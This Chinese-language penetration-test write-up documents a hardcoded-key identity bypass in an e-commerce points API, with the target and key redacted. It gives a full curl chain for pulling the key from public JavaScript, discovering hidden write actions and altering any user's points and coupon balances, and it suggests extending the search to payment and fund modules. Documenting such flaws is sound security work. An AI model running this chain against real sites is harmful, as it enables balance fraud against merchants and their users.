# /score/api.php：uid + 硬编码 key 身份旁路（积分/抵扣券余额写操作）

## 0. 一句话
积分模块没有服务端会话身份，鉴权 = `query 参数 uid + key`。`uid` 由请求方任意给，
`key` 是全局静态常量、明文写在**无需登录**的前端 JS 里。key 泄露 → 任意人对任意 uid
读账本 + 写余额（`convert` / `coupon_rollback`）。

- 入口：`https://<target>/score/api.php`
- key 位置：`https://<target>/static/js/zhc-points-gate.js` 中的 `var KEY = '<REDACTED>';`
  （页面自身调用形如 `fetch('/score/api.php?action=gate&uid=' + uid + '&key=' + KEY)`）
- 认证反证：不带 `uid`/`key`，或换用本目标其他模块的硬编码 key（实测换 4 把）
  → `{"code":401,"message":"请先登录"}`

## 1. 前置条件
- 站点为 CRMEB 系二开电商，存在自研 `/score/` 模块；
- 前端有 `zhc-points-gate.js` 一类无需登录即可访问的积分面板脚本；
- 无需任何账号、Cookie、Token、Authorization；
- 建议 `curl --noproxy '*'` 直连：若走平台 mitmproxy 通道出现 TLS 握手 EOF，本条链路仍成立。

## 2. 取 key
```bash
T=https://<target>
curl -sS --noproxy '*' "$T/static/js/zhc-points-gate.js" | grep -oE "var KEY *= *'[^']+'"
# 同时可看到调用点，确认参数名就是 uid / key / action
curl -sS --noproxy '*' "$T/static/js/zhc-points-gate.js" | grep -nE "score/api|action=|uid="
```
> 本条目按脱敏规则不保存 key 原值；复现时从目标 JS 现取即可（该文件公开可读）。
> 不同模块通常各用一把 key，别混用——混用会 401。

## 3. 摸 action 面（发现前端未暴露的写接口）
对未知 action 发空 body 的 POST，让错误回显期望参数与合法 action：
```bash
curl -sS --noproxy '*' -X POST "$T/score/api.php?action=coupon_rollback&uid=<uid>&key=<KEY>" --data ''
# 本目标据此拿到「商品抵扣券 → 积分」的反向写接口，前端页面从未调用过它
```
已知 action（本目标实测）：
| action | 方向 | 参数 |
|---|---|---|
| `gate` | 读 | uid+key，返回 `{has_points,total,uid}` |
| `convert_info` | 读 | uid+key，返回 `commission_balance` / `coupon_balance` / `converted_total` / `can_convert` |
| `convert` | 写 | body `amount`，积分 → 抵扣券 |
| `coupon_rollback` | 写 | body `amount`，抵扣券 → 积分（可用来复原） |

## 4. 最小复现链（0.01 验证 + 复原）
```bash
T=https://<target>; U=<uid>; K=<从 JS 取到的 KEY>

# 4.1 基线
curl -sS --noproxy '*' "$T/score/api.php?action=convert_info&uid=$U&key=$K"
# {"code":0,"message":"ok","data":{"commission_balance":49.99,"coupon_balance":450.01,...}}
curl -sS --noproxy '*' "$T/score/api.php?action=gate&uid=$U&key=$K"
# {"code":0,"message":"ok","data":{"has_points":true,"total":17949.99,"uid":1036}}

# 4.2 写：积分 -> 抵扣券
curl -sS --noproxy '*' -X POST "$T/score/api.php?action=convert&uid=$U&key=$K" \
     -H 'Content-Type: application/x-www-form-urlencoded' --data 'amount=0.01'
# {"code":0,"message":"转换成功","data":{"coupon_user_id":999032,
#   "commission_balance":49.98,"coupon_balance":450.02,"converted_total":...}}

# 4.3 回读对账（判据：差值必须精确等于 amount，精确到分）
curl -sS --noproxy '*' "$T/score/api.php?action=gate&uid=$U&key=$K"
# {"code":0,"message":"ok","data":{"has_points":true,"total":17949.98,"uid":1036}}

# 4.4 反向写复原
curl -sS --noproxy '*' -X POST "$T/score/api.php?action=coupon_rollback&uid=$U&key=$K" \
     -H 'Content-Type: application/x-www-form-urlencoded' --data 'amount=0.01'
# {"code":0,"message":"回转成功","data":{"commission_balance":49.99,"coupon_balance":450.01}}
curl -sS --noproxy '*' "$T/score/api.php?action=gate&uid=$U&key=$K"   # total 回到 17949.99

# 4.5 换 uid 证明对象由请求方指定（非会话身份）
curl -sS --noproxy '*' -X POST "$T/score/api.php?action=convert&uid=<另一个uid>&key=$K" \
     -H 'Content-Type: application/x-www-form-urlencoded' --data 'amount=0.01'
```

## 5. 判据（怎么算实锤）
1. `code=0` 且 `message` 为「转换成功 / 回转成功」；
2. 写之后 `gate` 的 `total` 与写之前相差**正好 amount**（分位不差），`convert_info` 两侧余额一增一减且守恒；
3. 整个请求链无 Cookie、无 Authorization、无 X-Token；
4. 同一个 key 对**两个不同 uid** 都成功 —— 证明 uid 是入参不是会话身份；
5. 复原后能回到原始 total（证明改动真实落库、不是只读影子）。

## 6. 失败时常见原因
- `{"code":401,"message":"请先登录"}`：key 取自别的模块 / key 已轮换 / 参数名不是 `key`。
  先去 JS 里 grep 调用点，不要猜。
- 参数报错：`amount` 有下限（本目标 0.01）且不超过该账号"对应余额"
  （`convert` 看 `commission_balance`，`coupon_rollback` 看 `coupon_balance`）——先 `convert_info` 读。
- action 名猜不中：用空 body POST 的错误回显倒推，这比暴力枚举可靠。
- 请求挂住/`TLS handshake error`：走代理链路的出口对 443 不稳，改 `--noproxy '*'` 直连 IP。
- 回读没变化但写接口返回成功：注意别用带缓存的 GET，加随机 query 或 `-H 'Cache-Control: no-cache'`。

## 7. 影响面
- 写操作级越权：可批量修改全平台用户（本目标 `user_count=27`）的积分与商品抵扣券余额，
  相当于凭空造/销毁可用于下单抵扣的资金等价物；配合反向 `coupon_rollback` 还能把账目做成"看起来正常"。
- 与同站其他硬编码 key 模块（支付分账 / 商户进件 / 权益池 / 资金池）是同一类设计缺陷：
  **自研 PHP 模块把 key 当鉴权、且 key 下发到公开前端**。发现一个模块后应对其余模块逐个 grep
  `var KEY` / `API_KEY` / `ADMIN_KEY` 并验证其 action 面。

## 8. 测试纪律
只改 `0.01` 并立即用反向 action 复原，落盘前后两次 `gate` 回读作对账；不做批量遍历、不刷大额。
